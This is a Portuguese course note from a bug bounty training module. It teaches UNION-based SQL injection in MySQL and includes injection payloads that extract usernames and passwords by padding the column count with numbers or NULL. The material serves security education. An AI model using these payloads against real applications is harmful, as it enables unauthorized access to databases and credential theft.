---
tipo: curso
notion_id: 1c3b843c69aa81ada8cfd1db933c7cbf
fonte_url: https://app.notion.com/p/1c3b843c69aa81ada8cfd1db933c7cbf
titulo_original: Union Clause
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- SQL Injection Fundamentals
- SQL Injection Notes
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:41:29.710Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/SQL Injection Fundamentals/SQL Injection Notes/Union Clause 1c3b843c69aa81ada8cfd1db933c7cbf.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: SQL Injection Fundamentals
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# Union Clause

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#SQL Injection Fundamentals|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Página: 11
Assunto: SQL Injections

### Injeção de SQL com Cláusula UNION

Até agora, apenas manipulamos a consulta original para subverter a lógica da aplicação web e contornar a autenticação, usando o operador OR e comentários. No entanto, outro tipo de injeção de SQL é injetar consultas SQL inteiras que são executadas junto com a consulta original. Esta seção demonstrará isso usando a cláusula UNION do MySQL para realizar a injeção de SQL UNION.

### UNION

Antes de começarmos a aprender sobre a injeção UNION, devemos primeiro aprender mais sobre a cláusula UNION do SQL. A cláusula UNION é usada para combinar resultados de várias instruções SELECT. Isso significa que, através de uma injeção UNION, seremos capazes de SELECT e extrair dados de todo o DBMS, de várias tabelas e bancos de dados. Vamos tentar usar o operador UNION em um banco de dados de exemplo. Primeiro, vejamos o conteúdo da tabela ports:

```
mysql> SELECT * FROM ports;

+----------+-----------+
| code     | city      |
+----------+-----------+
| CN SHA   | Shanghai  |
| SG SIN   | Singapore |
| ZZ-21    | Shenzhen  |
+----------+-----------+
3 rows in set (0.00 sec)
```

Em seguida, vejamos a saída da tabela ships:

```
mysql> SELECT * FROM ships;

+----------+-----------+
| Ship     | city      |
+----------+-----------+
| Morrison | New York  |
+----------+-----------+
1 rows in set (0.00 sec)
```

Agora, vamos tentar usar UNION para combinar ambos os resultados:

```
mysql> SELECT * FROM ports UNION SELECT * FROM ships;

+----------+-----------+
| code     | city      |
+----------+-----------+
| CN SHA   | Shanghai  |
| SG SIN   | Singapore |
| Morrison | New York  |
| ZZ-21    | Shenzhen  |
+----------+-----------+
4 rows in set (0.00 sec)
```

Como podemos ver, o UNION combinou a saída de ambas as instruções SELECT em uma só, então entradas da tabela ports e da tabela ships foram combinadas em uma única saída com quatro linhas. Como podemos ver, algumas das linhas pertencem à tabela ports, enquanto outras pertencem à tabela ships.

**Nota:** Os tipos de dados das colunas selecionadas em todas as posições devem ser os mesmos.

### Colunas Iguais

Uma instrução UNION só pode operar em instruções SELECT com um número igual de colunas. Por exemplo, se tentarmos unir duas consultas que têm resultados com um número diferente de colunas, obteremos o seguinte erro:

```
mysql> SELECT city FROM ports UNION SELECT * FROM ships;

ERROR 1222 (21000): The used SELECT statements have a different number of columns
```

A consulta acima resulta em um erro, pois a primeira SELECT retorna uma coluna e a segunda SELECT retorna duas. Uma vez que temos duas consultas que retornam o mesmo número de colunas, podemos usar o operador UNION para extrair dados de outras tabelas e bancos de dados.

Por exemplo, se a consulta for:

```sql
SELECT * FROM products WHERE product_id = 'user_input'
```

Podemos injetar uma consulta UNION na entrada, de modo que linhas de outra tabela sejam retornadas:

```sql
SELECT * from products where product_id = '1' UNION SELECT username, password from passwords-- '
```

A consulta acima retornaria entradas de nome de usuário e senha da tabela passwords, assumindo que a tabela products tenha duas colunas.

### Colunas Desiguais

Descobriremos que a consulta original geralmente não tem o mesmo número de colunas que a consulta SQL que queremos executar, então teremos que contornar isso. Por exemplo, suponha que só tínhamos uma coluna. Nesse caso, queremos SELECT, podemos colocar dados falsos para as colunas restantes necessárias, de modo que o número total de colunas com as quais estamos unindo permaneça o mesmo da consulta original.

Por exemplo, podemos usar qualquer string como nossos dados falsos, e a consulta retornará a string como sua saída para aquela coluna. Se usarmos UNION com a string "junk", a consulta SELECT seria SELECT "junk" FROM passwords, que sempre retornará "junk". Também podemos usar números. Por exemplo, a consulta SELECT 1 FROM passwords sempre retornará 1 como saída.

**Nota:** Ao preencher outras colunas com dados falsos, devemos garantir que o tipo de dado corresponda ao tipo de dado das colunas, caso contrário, a consulta retornará um erro. Para simplificar, usaremos números como nossos dados falsos, o que também será útil para rastrear as posições de nossas cargas, como discutiremos mais tarde.

**Dica:** Para injeções de SQL avançadas, podemos simplesmente usar 'NULL' para preencher outras colunas, pois 'NULL' se encaixa em todos os tipos de dados.

A tabela products tem duas colunas no exemplo acima, então temos que unir com duas colunas. Se quisermos obter apenas uma coluna, por exemplo, username, temos que fazer username, 2, de modo que tenhamos o mesmo número de colunas:

```sql
SELECT * from products where product_id = '1' UNION SELECT username, 2 from passwords
```

Se tivéssemos mais colunas na tabela da consulta original, teríamos que adicionar mais números para criar as colunas restantes necessárias. Por exemplo, se a consulta original usasse SELECT em uma tabela com quatro colunas, nossa injeção UNION seria:

```sql
UNION SELECT username, 2, 3, 4 from passwords-- '
```

Esta consulta retornaria:

```
mysql> SELECT * from products where product_id UNION SELECT username, 2, 3, 4 from passwords-- '

+-----------+-----------+-----------+-----------+
| product_1 | product_2 | product_3 | product_4 |
+-----------+-----------+-----------+-----------+
|   admin   |    2      |    3      |    4      |
+-----------+-----------+-----------+-----------+
```

Como podemos ver, nossa saída desejada da consulta 'UNION SELECT username FROM passwords' é encontrada na primeira coluna da segunda linha, enquanto os números preencheram as colunas restantes.
